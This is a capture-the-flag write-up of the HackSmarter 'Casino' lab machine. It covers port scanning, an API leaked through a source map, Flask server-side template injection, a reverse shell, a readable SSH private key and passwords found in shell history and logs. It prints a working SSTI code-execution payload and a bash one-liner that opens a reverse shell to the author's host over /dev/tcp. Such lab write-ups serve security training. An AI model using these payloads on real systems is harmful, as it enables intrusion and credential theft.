---

title: "HackSmarter Casino Writeup | Prom3thean"
description: "A HackSmarter Casino walkthrough covering Flask SSTI exploitation, remote code execution, SSH private key exposure, credential discovery, and Linux privilege escalation."
head:

- - meta
  - property: og:type
    content: article
- - meta
  - property: og:site_name
    content: Prom3thean
- - meta
  - property: og:title
    content: "HackSmarter Casino Writeup | Prom3thean"
- - meta
  - property: og:description
    content: "A walkthrough covering Flask SSTI, remote code execution, SSH key exposure, credential discovery, and Linux privilege escalation."

---

# Casino - HackSmater.org

## Recon

I ran `rustscan` and found three open TCP ports `SSH (TCP 22 & TCP 2222)` , `HTTP (TCP 80)`.Then i ran nmap with script and version scan for that open ports.

### Rustscan
```bash
rustscan -a 10.0.16.100
.----. .-. .-. .----..---.  .----. .---.   .--.  .-. .-.
| {}  }| { } |{ {__ {_   _}{ {__  /  ___} / {} \ |  `| |
| .-. \| {_} |.-._} } | |  .-._} }\     }/  /\  \| |\  |
`-' `-'`-----'`----'  `-'  `----'  `---' `-'  `-'`-' `-'
The Modern Day Port Scanner.
________________________________________
: http://discord.skerritt.blog         :
: https://github.com/RustScan/RustScan :
 --------------------------------------
Real hackers hack time ⌛

[~] The config file is expected to be at "/home/prom3thean/.rustscan.toml"
[!] File limit is lower than default batch size. Consider upping with --ulimit. May cause harm to sensitive servers
[!] Your file limit is very small, which negatively impacts RustScan's speed. Use the Docker image, or up the Ulimit with '--ulimit 5000'. 
Open 10.0.16.100:22
Open 10.0.16.100:80
Open 10.0.16.100:2222

```

### Nmap
```bash
nmap -sCV -p 22,80,2222 10.0.16.100
Starting Nmap 7.92 ( https://nmap.org ) at 2026-12-05 00:15 EST
Nmap scan report for 10.0.16.100
Host is up (0.47s latency).

PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.18 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 3e:48:79:f3:3d:1e:4d:ff:b9:31:b1:a9:03:93:bc:ce (ECDSA)
|_  256 bd:80:69:c6:71:c1:86:94:22:b6:c1:88:81:ad:43:4c (ED25519)
80/tcp   open  http    Werkzeug/3.1.8 Python/3.10.18
| fingerprint-strings: 
|   FourOhFourRequest: 
|     HTTP/1.1 404 NOT FOUND
|     Server: Werkzeug/3.1.8 Python/3.10.18
|     Date: Sat, 05 Dec 2026 05:16:00 GMT
|     Content-Type: text/html; charset=utf-8
<SNIP>
2222/tcp open  ssh     OpenSSH 8.4p1 Debian 5+deb11u7 (protocol 2.0)
| ssh-hostkey: 
|   3072 7d:c5:f5:ba:03:3e:f0:76:5c:9d:47:b6:39:b5:c7:a4 (RSA)
|   256 ed:5d:fa:ea:74:a0:56:b1:39:59:fc:c5:22:1e:5e:bd (ECDSA)
|_  256 50:31:d9:54:80:42:b8:44:cb:40:66:ea:cf:8f:cf:37 (ED25519)
1 service unrecognized despite returning data. If you know the service/version, 
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 121.64 seconds

```

### Port 80 (HTTP)

There is a wifi captive portal running on port 80.We have to find a valid room number and a guest last name to login


![](assets/casino/file-20261205001632102.png)

![](assets/casino/file-20261205003835743.png)

The application is built using python and flask framework.

![](assets/casino/file-20261207215924055.png)


While inspecting the website source code I discovered a javascript file.

![](assets/casino/file-20261207213915577.png)

### js files

In `app.min.js` file there is a source map reference to`app.min.js.map`.
That source map file reveals a oiginal source code and a API endpoint `/api/v1/rooms/status?status=occupied` 

```js
curl http://10.0.16.100/static/js/app.min.js
function initPortal(){
console.log("Hack Smarter World WiFi Gateway Active");}
document.addEventListener("DOMContentLoaded",initPortal);
//# sourceMappingURL=app.min.js.map

```

```json
curl http://10.0.16.100/static/js/app.min.js.map
{ 
        "version": 3, 
        "file": "app.min.js", 
        "sources": ["src/api/roomVerification.js"], 
        "sourcesContent": [ 
                "// Front-Desk Kiosk API verification helper\nasync function checkRoomStatus(roomNum) {\n const res = await fetch('/api/v1/rooms/status?status=occupied');\n return await res.json();\n}"
  ]
}
```


We can retrieve a list of room details by requesting the identified API endpoint.

```json
 curl -s http://10.0.16.100/api/v1/rooms/status?status=occupied | jq
{
  "filter": "occupied",
  "rooms": [
    {
      "checkout": "2026-08-11",
      "guest_name": "Smith",
      "id": 1,
      "room_number": 105,
      "status": "occupied",
      "tier": "Standard Guest"
    },
    {
      "checkout": "2026-08-23",
      "guest_name": "Johnson",
      "id": 2,
      "room_number": 107,
      "status": "occupied",
      "tier": "Executive Suite"
    },
    {
```

Then i used one of room details to login to the captive portal.

![](assets/casino/file-20261205004441657.png)

We can change our display name from profile page.I added a simple SSTI payload 
```py
{{ 7*7 }}
``` 
to check input in vulnerable to SSTI and it return as 49.So confirm there is a SSTI vulnerability.

![](assets/casino/file-20261205004958114.png)


![](assets/casino/file-20261205004852456.png)


## Shell as www-data

To perform a RCE i used the following paylod.

```
{{ request.application.__globals__.__builtins__.__import__('os').popen('id').read() }}
```


![](assets/casino/file-20261205005848024.png)


And then i changed it to a bash one liner and got a shell as www-data.
```
{{ request.application.__globals__.__builtins__.__import__('os').system("bash -c 'bash -i >& /dev/tcp/10.200.132.135/4444 0>&1'") }}
```


```bash
 penelope 
[+] Listening for reverse shells on 0.0.0.0:4444 -> 127.0.0.1 • 192.168.8.156 • 192.168.240.1 • 192.168.56.1 • 10.10.10.1 • 192.168.60.1 • 172.17.0.1 • 10.200.132.135
➤  🏠 Main Menu (m) 💀 Payloads (p) 🔄 Clear (Ctrl-L) 🚫 Quit (q/Ctrl-C)
[+] [New Reverse Shell] => 0dac78de2770 10.1.218.161 Linux-x86_64 👤 www-data(33) 😍 Session ID <1>
[+] ⭐ Agent deployed via /usr/local/bin/python3
[+] Interacting with session [1] • PTY • Menu key F12 ⇐
[+] Session log: /home/prom3thean/.penelope/sessions/0dac78de2770~10.1.218.161-Linux-x86_64/2026_12_05-01_16_08-194-www-data_33.log
───────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────

www-data@0dac78de2770:/app/app$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)

```

We can capture user flag from george user home directory.

```bash
www-data@0dac78de2770:/home/george$ cat user.txt 
HSM{REDACTED}
```
## Privilege Escalation

### www-data -> George
Since the flag hints about george's ssh key, I checked his .ssh directory and find out everyone can read his SSH private key.Then can copied it and login to SSH as george.

```bash
www-data@0dac78de2770:/home/george/.ssh$ ls -la
total 20
drwxr-xr-x 2 george george 4096 Dec  5 05:55 .
drwxr-xr-x 3 george george 4096 Dec  5 05:55 ..
-rw-r--r-- 1 george george  399 Dec  5 05:55 authorized_keys
-rw-r--r-- 1 george george 1823 Dec  5 05:55 id_rsa
-rw-r--r-- 1 george george  399 Dec  5 05:55 id_rsa.pub
www-data@0dac78de2770:/home/george/.ssh$ cat id_rsa
-----BEGIN OPENSSH PRIVATE KEY-----
b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAABFwAAAAdzc2gtcn
NhAAAAAwEAAQAAAQEAvWJn/nNKRyHQ+3WVFKuqNFD3GmZvvssM5cjindUffx6jU7fQxih8
<SNIP>
```

```bash
ssh george@10.1.218.161 -i id_rsa -p 2222
george@0dac78de2770:~$ id
uid=1000(george) gid=1000(george) groups=1000(george)
```

### George -> David
There is lot of info in the history.Most importantly there is david user password.

```bash
 george@0dac78de2770:~$ history
    1  cd /var/www/app
    2  ls -la
    3  systemctl status gunicorn
    4  python3 -m pip install -r requirements.txt
    5  tail -f /var/log/syslog
    6  cat /etc/netplan/01-netcfg.yaml
    7  uptime
    8  htop
    9  ifconfig
   10  netstat -tulpn
   11  cd /etc/ssh/
   12  cat sshd_config | grep -v '^#'
   13  cd /home/george
   14  ls -la
   15  ssh-keygen -t rsa -b 2048
   16  cat .ssh/id_rsa.pub >> .ssh/authorized_keys
   17  chmod 644 .ssh/id_rsa
   18  sudo systemctl restart ssh
   19  w
   20  whoami
   21  df -h
   22  free -m
   23  su david
   24  <REDACTED>
   25  exit
   26  history -c
   27  mysql -u david -p'<REDACTED>' -h 127.0.0.1 resort_db
   28  cd /opt/
   29  ls -la
   30  cat /var/log/provisioning.log
   31  echo "Restarting service..."
   32  python3 app.py
   33  ps aux | grep python
   34  curl http://127.0.0.1/api/v1/rooms/status
   35  curl http://127.0.0.1/login
   36  clear
   37  date
   38  ping -c 4 8.8.8.8
   39  dig hacksmarter.sec
   40  cat /etc/hosts
   41  sudo ufw status
   42  traceroute 10.40.0.1

```


```bash
george@0dac78de2770:~$ su david
Password: 
david@0dac78de2770:/home/george$ id
uid=1001(david) gid=1001(david) groups=1001(david),4(adm)
```

### David -> Root

User david is in `adm` group.`adm` group is a built in system group used for system monitoring.And anyone in that group can read logs files in `/var/log` directory without requiring root privileges.Since history shows that david previously accesed`/var/log/provisioning.log`,I decided to inspect it and found the root user password in plaintext.

```bash
david@0dac78de2770:~$ cat /var/log/provisioning.log 
2026-08-01 03:14:02 [INFO] Starting automated cluster provisioning for Hack Smarter World host node...
2026-08-01 03:14:15 [INFO] Configuring network interfaces eth0 (VLAN 402)...
2026-08-01 03:14:22 [INFO] Initializing MariaDB production instance...
2026-08-01 03:14:28 [INFO] Seeding resort guest database tables...
2026-08-01 03:14:30 [SUCCESS] Applied security policy for root access.
2026-08-01 03:14:31 [DEBUG] Saved system root sync credential: <REDACTED>
2026-08-01 03:14:35 [INFO] Generating SSH host key certificates...
2026-08-01 03:14:45 [INFO] Deployment completed successfully.
```


```bash
david@0dac78de2770:~$ su root
Password: 
root@0dac78de2770:/home/david# cd
root@0dac78de2770:~# ls
root.txt
root@0dac78de2770:~# cat root.txt
HSM{REDACTED}
```

